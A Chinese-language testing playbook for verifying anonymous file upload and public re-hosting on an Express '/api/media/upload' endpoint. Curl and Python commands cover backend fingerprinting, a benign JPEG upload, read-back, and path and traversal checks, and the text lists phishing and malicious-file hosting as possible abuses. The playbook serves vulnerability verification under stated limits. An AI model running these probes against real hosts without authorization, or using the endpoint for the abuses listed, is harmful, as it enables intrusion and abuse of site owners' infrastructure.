# Express `/api/media/upload` 零鉴权匿名文件上传 → 同域公开静态托管

## 适用 / 指纹
- 响应头 `x-powered-by: Express`；`/api` 前缀是真实 JSON 路由（不存在的 `/api/*` 回 JSON 404，而不是 200 text/html 的 SPA 兜底页）
- 上传：`POST /api/media/upload`，`multipart/form-data`，文件字段名固定 `file`
- 回读：`GET /api/media/uploads/<服务端生成名>`（与上传同域，无任何凭据）
- 落盘目录与文件名由服务端强制生成，客户端提交的 `filename` / `folder` / `path` / `subdir` 全部被丢弃

## 前置条件
- 零账号、零 Cookie、零 Authorization / Token（前提：该 `/api` 前缀整体没挂鉴权中间件）
- 一枚合法小图（1x1 JPEG，631B，magic `ffd8ffe0`，结尾 `ffd9`）
- 目标 443 可达（Cloudflare 前置的默认路径即可，无需绕行）

## 步骤 0：立假阳性基线 + 确认真实后端
```bash
HOST='<target-host>'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'

# 不存在路径：若是 200 + text/html + 数百字节 => SPA 兜底，后面同形同大小的 200 一律不算路由
curl -sk --noproxy '*' -A "$UA" -D- -o base.bin \
  "https://$HOST/api/artex_no_such_$RANDOM"

# 媒体路由的 JSON 404 对照（证明 Express 后端真实挂在 /api）
curl -sk --noproxy '*' -A "$UA" -D- -o- \
  "https://$HOST/api/media/artex_no_such_1"
# 期望：404 + application/json {"success":false,"error":"文件不存在"}
```

## 步骤 1：证明路由存在且零鉴权（空 multipart）
```bash
B='----------------ARTEXBOUNDARY'
curl -sk --noproxy '*' -A "$UA" -X POST "https://$HOST/api/media/upload" \
  -H "Content-Type: multipart/form-data; boundary=$B" --data-binary "--$B--" -D-
# 期望：400 + application/json + x-powered-by: Express
#       {"success":false,"error":"没有文件上传"}
```
判据：返回上述 JSON 400（而不是 401/403，也不是 SPA 的 200 text/html）即说明——路由真实挂载在 Express 后端、必填项是文件字段、且未要求任何凭据。

## 步骤 2：匿名上传
```bash
# 造一枚合法 1x1 JPEG（下面这份实测 631B / ffd8ffe0 / ffd9，已验证可解码）
python3 - <<'PY'
import base64
b64 = (
 "/9j/4AAQSkZJRgABAQAAAQABAAD/2wBDAAoHBwgHBgoICAgLCgoLDhgQDg0NDh0VFhEYIx8lJCIfIiEmKzcvJik0KSEi"
 "MEExNDk7Pj4+JS5ESUM8SDc9Pjv/2wBDAQoLCw4NDhwQEBw7KCIoOzs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7"
 "Ozs7Ozs7Ozs7Ozs7Ozs7Ozs7Ozv/wAARCAABAAEDASIAAhEBAxEB/8QAHwAAAQUBAQEBAQEAAAAAAAAAAAECAwQFBgcI"
 "CQoL/8QAtRAAAgEDAwIEAwUFBAQAAAF9AQIDAAQRBRIhMUEGE1FhByJxFDKBkaEII0KxwRVS0fAkM2JyggkKFhcYGRol"
 "JicoKSo0NTY3ODk6Q0RFRkdISUpTVFVWV1hZWmNkZWZnaGlqc3R1dnd4eXqDhIWGh4iJipKTlJWWl5iZmqKjpKWmp6ip"
 "qrKztLW2t7i5usLDxMXGx8jJytLT1NXW19jZ2uHi4+Tl5ufo6erx8vP09fb3+Pn6/8QAHwEAAwEBAQEBAQEBAQAAAAAA"
 "AAECAwQFBgcICQoL/8QAtREAAgECBAQDBAcFBAQAAQJ3AAECAxEEBSExBhJBUQdhcRMiMoEIFEKRobHBCSMzUvAVYnLR"
 "ChYkNOEl8RcYGRomJygpKjU2Nzg5OkNERUZHSElKU1RVVldYWVpjZGVmZ2hpanN0dXZ3eHl6goOEhYaHiImKkpOUlZaX"
 "mJmaoqOkpaanqKmqsrO0tba3uLm6wsPExcbHyMnK0tPU1dbX2Nna4uPk5ebn6Onq8vP09fb3+Pn6/9oADAMBAAIRAxEA"
 "PwD2aiiigD//2Q==")
open('tiny.jpg','wb').write(base64.b64decode(b64))
PY
# 自检：应为 631 字节，前 4 字节 ffd8ffe0，后 2 字节 ffd9

curl -sk --noproxy '*' -A "$UA" -X POST "https://$HOST/api/media/upload" \
  -H "Origin: https://$HOST" -H "Referer: https://$HOST/" \
  -F "file=@tiny.jpg;filename=artex_probe.jpg;type=image/jpeg" -D-
# 期望：200 application/json
# {"success":true,"data":{"filename":"<epoch>-<rand>.jpg",
#  "path":"uploads/<epoch>-<rand>.jpg","mimetype":"image/jpeg","size":631,"originalSize":631}}
```
注意：提交的 `filename` 被服务端丢弃，落盘名由服务端生成（形如 `<毫秒时间戳>-<随机数>.<ext>`）——记下 `data.filename` / `data.path`。

## 步骤 3：回读闭环（决定性判据）
```bash
curl -sk --noproxy '*' -A "$UA" -o rb.bin -D- \
  "https://$HOST/api/media/uploads/<data.filename>"
sha256sum tiny.jpg rb.bin
xxd -l 16 rb.bin
```
期望：`200` + `content-type: image/jpeg` + `content-length` 等于上传字节数 + `cache-control: public, max-age=...`；两个 sha256 **完全相同**（逐字节一致），头部 `ffd8ffe0 ... JFIF`。
→ 匿名写入 + 任意第三方匿名取回 = 公开静态托管原语成立。

## 步骤 4：否定任意路径写入（必做，决定定级）
```bash
curl -sk --noproxy '*' -A "$UA" -X POST "https://$HOST/api/media/upload" \
  -H "Origin: https://$HOST" -H "Referer: https://$HOST/" \
  -F "file=@tiny.jpg;filename=artex_probe2.jpg;type=image/jpeg" \
  -F "folder=artexdir_x" -F "path=artexdir_x" -F "subdir=artexdir_x"
# 期望：data.path 仍为 uploads/<服务端生成名>；响应体 grep 'artexdir_' 命中 0
```
命中即说明目录/路径参数没有控制位，**不构成任意路径写入**（不要按 critical/high 报）。

## 步骤 5：列举与穿越边界
```bash
curl -sk --noproxy '*' -A "$UA" -D- "https://$HOST/api/media/uploads/"
# 期望：500 application/json {"success":false,"error":"服务器错误"} => 目录不可列举，只能按已知名取

curl -sk --noproxy '*' -A "$UA" --path-as-is -D- -o /dev/null \
  "https://$HOST/api/media/uploads/../uploads/<data.filename>"
# 期望：200 且返回的就是自己目录内同一份文件 => 仅同目录归一化，不是跨目录穿越
```

## 成功判据（四项全正向才成立）
1. 空 multipart → 400 JSON「没有文件上传」（路由存在且零鉴权）
2. 带文件 → 200 JSON，`data.path` 落在 `uploads/`
3. 零凭据 GET 该 path → 200 原始字节、sha256 与上传件一致、`cache-control: public`
4. `folder/path/subdir` 被忽略（否定任意路径写入）

## 常见失败原因 / 排查
- **401 / 403**：该部署加了鉴权中间件或 CF WAF 规则；本条不成立，不要硬判。
- **400 但错误文案不同**：路由存在但字段名不是 `file`——去前端 JS 里搜 `media/upload` 找真实字段名。
- **200 但 text/html 数百字节、且与随机路径同尺寸**：SPA 兜底，后端不在该 vhost；换 Host/SNI 或 `--resolve` 钉源站。
- **200 但 `data.path` 不在 `uploads/`**：落盘策略不同（对象存储/其它目录），需另测回读域名。
- **GET 回读不是原始字节**（HTML/错误页）：未构成公开托管，降级为「仅上传」。
- **413 / 500**：命中大小上限或后端磁盘/权限问题，换更小的合法图片复测。
- **multipart 被改写 / 返回 000**：必须 `curl --noproxy '*'` 直连（本机 mitm 代理是最大假阴性来源）。

## 影响与边界
- 影响：匿名者可在该业务域下写入文件并获公开直链（同域可信域名的文件托管面）——可用于恶意文件/钓鱼页托管、占满存储，以及借可信域名绕过邮件/IM 的链接信誉检查。
- 边界：目录与文件名均不可控 ⇒ 不是「任意路径任意文件写入」；目录不可列举 ⇒ 只能拿到自己上传时返回的直链；`mimetype`/扩展名白名单、单文件/总量上限、速率限制**未验证**（升级前必须先测，别假设可传 HTML/SVG）。
- 复现红线：只传无害图片，不上传可执行内容（.php/.sh/.py/.html），不覆盖、不删除现网文件；单目标写 2 次即够，串行 ≥3s。